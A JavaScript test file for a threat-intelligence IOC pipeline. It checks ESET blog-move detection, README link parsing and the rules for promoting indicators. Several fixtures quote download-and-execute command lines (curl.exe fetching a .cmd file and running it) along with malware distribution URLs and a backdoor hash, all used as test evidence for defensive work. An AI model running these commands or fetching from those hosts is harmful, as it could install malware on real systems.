/**
 * Review batch 36273–36312, second pass.
 *
 * A. ESET moved its research blog from welivesecurity.com to eset.com/blog:
 *    11 already finalized reports were imported again under the new address.
 *    Only the publisher's own redirect proves the move.
 * B. ESET IOC pack READMEs: the sentence that says where the blog post is
 *    available yielded its link as a linked IOC, on the former host or the
 *    blog's front page.
 * C. Promotion refused values whose exact role the publisher states
 *    ("offers the malicious … APK file for download at <url>", "<url>, which
 *    acts as a file stager …"). Still analyst-only, with corroboration.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { distinctiveArticleSlug, findMovedArticleKeys, proveMovedFrom, withMovedArticleProof } from './movedArticle.js';
import { resolveSourceIdentity } from './sourceIdentity.js';
import { parseIocSourceContent } from './iocSources/parseContent.js';
import { readmePublicationLinks } from './iocSources/campaignScope.js';
import { classifyPromoteEligibility } from './promotion.js';

const OLD = 'https://www.welivesecurity.com/en/eset-research/webworm-new-burrowing-techniques/';
const NEW = 'https://www.eset.com/blog/en/research/webworm-new-burrowing-techniques/';
const KEY = (u) => resolveSourceIdentity({ submittedUrl: u }).keys[0].key;
const redirects = (map, calls = []) => async (url) => {
  calls.push(url);
  if (map[url] === 'throw') throw new Error('unreachable');
  return { finalUrl: map[url] || url };
};

test('A: only a redirect to exactly the other address proves a move', async () => {
  const proof = await proveMovedFrom(OLD, [KEY(NEW)], { fetchUrl: redirects({ [OLD]: NEW }) });
  assert.equal(proof.key, KEY(OLD));
  assert.deepEqual(proof.evidence, ['moved_from']);
  assert.equal(await proveMovedFrom(OLD, [KEY(NEW)], { fetchUrl: redirects({}) }), null, 'same slug, no redirect');
  assert.equal(await proveMovedFrom(OLD, [KEY(NEW)], { fetchUrl: redirects({ [OLD]: 'https://www.eset.com/' }) }), null, 'redirect to a front page');
  assert.equal(await proveMovedFrom(OLD, [KEY(NEW)], { fetchUrl: redirects({ [OLD]: 'https://www.eset.com/blog/en/research/another-article-entirely/' }) }), null);
});

test('A: the slug only selects which stored addresses are asked', async () => {
  assert.equal(distinctiveArticleSlug(NEW), 'webworm-new-burrowing-techniques');
  for (const u of ['https://a.example/blog/research/', 'https://securelist.com/x/122281/', 'not a url']) assert.equal(distinctiveArticleSlug(u), null);
  const calls = [];
  const db = { query: async () => ({ rows: [
    { id: 1, source_url: OLD },
    { id: 2, source_url: 'https://www.eset.com/blog/en/other/webworm-new-burrowing-techniques/' },
    { id: 3, source_url: 'https://copycat.example/webworm-new-burrowing-techniques-analysis/' },
    { id: 4, source_url: 'https://down.example/webworm-new-burrowing-techniques/' }
  ] }) };
  const keys = await findMovedArticleKeys(db, { reportId: 9, url: NEW, keys: [{ key: KEY(NEW) }] },
    { fetchUrl: redirects({ [OLD]: NEW, 'https://down.example/webworm-new-burrowing-techniques/': 'throw' }, calls) });
  assert.deepEqual(keys.map((k) => k.key), [KEY(OLD)]);
  assert.deepEqual(calls, [OLD, 'https://down.example/webworm-new-burrowing-techniques/'], 'same host and other slugs are never contacted');
});

test('A: the proof joins two stored identities in either order', async () => {
  const deps = { fetchUrl: redirects({ [OLD]: NEW }) };
  const [o, n] = [resolveSourceIdentity({ submittedUrl: OLD }), resolveSourceIdentity({ submittedUrl: NEW })];
  const shared = ([a, b]) => a.keys.filter((k) => b.keys.some((x) => x.key === k.key)).length;
  assert.equal(shared(await withMovedArticleProof(o, n, deps)), 1);
  assert.equal(shared(await withMovedArticleProof(n, o, deps)), 1);
  assert.equal(shared(await withMovedArticleProof(o, n, { fetchUrl: redirects({}) })), 0);
});

const README = (pointer, extra = '') => `== Webworm -- Indicators of Compromise\n\n${pointer}\n\n=== Files\n\n[options="header"]\n|===\n|SHA-1 |Description\n|\`CB4E50433336707381429707F59C3CBE8D497D98\` |Backdoor\n|===\n${extra}`;
const parse = (body) => parseIocSourceContent({
  body, contentType: 'text/plain', url: 'https://raw.githubusercontent.com/eset/malware-ioc/x/webworm/README.adoc',
  path: 'webworm/README.adoc', sourcePublicId: 's', reportScope: { reportUrl: NEW, reportTitle: 'Webworm: New burrowing techniques' }
});
const values = (r, type) => r.candidates.filter((c) => c.candidate_type === type).map((c) => c.normalized_value);

test('B: the README sentence that points at the blog post yields no linked IOC', async () => {
  for (const link of ['https://www.welivesecurity.com/en/', OLD]) {
    const r = await parse(README(`The blog post about Webworm's new burrowing techniques is available on\nWeLiveSecurity at ${link}`));
    assert.equal(r.ok, true);
    assert.deepEqual(values(r, 'url'), [], link);
    assert.deepEqual(values(r, 'sha1'), ['cb4e50433336707381429707f59c3cbe8d497d98']);
  }
});

test('B: a payload URL, also one listed next to the pointer, stays a linked IOC', async () => {
  const pointer = 'The blog post is available on WeLiveSecurity at https://www.welivesecurity.com/en/';
  const r = await parse(README(pointer, '\n=== Network\n\n----\nhttp://www.lawwell[.]co.kr/upload/me.jpg\n----\n'));
  assert.deepEqual(values(r, 'url'), ['http://www.lawwell.co.kr/upload/me.jpg']);
  const both = 'The report is available at https://evil.example/a and the dropper used https://evil.example/a too.';
  assert.equal(readmePublicationLinks(both).size, 0, 'a URL used anywhere else is not only a reference');
  assert.equal(readmePublicationLinks('The malware is available at https://evil.example/x').size, 0);
});

const row = (type, value, text, extra = {}) => ({
  id: 1, candidate_type: type, normalized_value: value, original_value: value, is_ioc: true, assessment: 'context_only',
  match_state: 'context_only', role: 'reference', review_status: 'pending', source_assertion: 'body_mention',
  has_original_document_occurrence: true, evidence_text: text,
  evidence: {
    policy_decision: 'context_only_narrative_with_authoritative_scope', source_relation: 'contextual', document_has_authoritative_scope: true,
    occurrences: [{ zone: 'report_body', surrounding_text: text, occurrence_kind: 'narrative_mention' }], ...extra
  }
});
const NOTE = 'Publisher names this exact address as the delivery point.';
const APK = 'Further investigation led us to the distribution website – bad-broker[.]info – which offers the malicious Android application package (APK) file for download at bad-broker[.]info/media/android.apk.';

test('C: the publisher\'s statement about this exact value makes it promotable with corroboration', () => {
  for (const c of [
    row('url', 'bad-broker.info/media/android.apk', APK),
    row('url', 'bad-broker.info/media/ios.ipa', 'The iOS app is distributed as an unsigned IPA directly from the operator\'s website (bad-broker[.]info/media/ios.ipa), never via the App Store'),
    row('url', 'https://github.com/actor-x/WordPress', 'The messages revealed the GitHub repository https://github[.]com/actor-x/WordPress, which acts as a file stager for other tools and malware.'),
    row('url', 'https://databox1.net/ue/c/RT', 'cmd.exe /c timeout /t 1 >nul&curl.exe -sSL --max-time 90 -o C:\\Users\\a\\Temp\\z.cmd https[:]//databox1[.]net/ue/c/RT <nul&C:\\Users\\a\\Temp\\z.cmd')
  ]) {
    assert.equal(classifyPromoteEligibility(c).code, 'promote_corroboration_required', c.normalized_value);
    assert.equal(classifyPromoteEligibility(c, { corroboration: NOTE }).ok, true, c.normalized_value);
  }
});

test('C: near misses stay refused', () => {
  for (const c of [
    row('domain', 'bad-broker.info', APK),
    row('url', 'bad-broker.info/media', APK),
    row('url', 'https://play.vendor.net/app', 'The malicious app imitates the genuine client offered for download at https://play.vendor.net/app.'),
    row('url', 'https://vendor.net/tool', 'The legitimate tool is available for download at https://vendor.net/tool.'),
    row('url', 'https://github.com/org/repo', 'The actor forked https://github.com/org/repo, which serves as a template for web projects.'),
    row('url', 'https://databox1.net/ue/x/hD', 'curl.exe -sSL --max-time 90 -o vclreg.exe https[:]//databox1[.]net/ue/x/hD'),
    row('url', 'https://vendor.net/i.cmd', 'curl.exe -o i.cmd https://vendor.net/i.cmd & i.cmd')
  ]) assert.equal(classifyPromoteEligibility(c, { corroboration: NOTE }).ok, false, c.normalized_value);
  const provider = row('url', 'https://github.com/actor-x/WordPress', 'https://github[.]com/actor-x/WordPress, which acts as a file stager for malware.', { policy_decision: 'context_only_provider_service' });
  assert.equal(classifyPromoteEligibility(provider, { corroboration: NOTE }).ok, false, 'never over a provider policy');
});
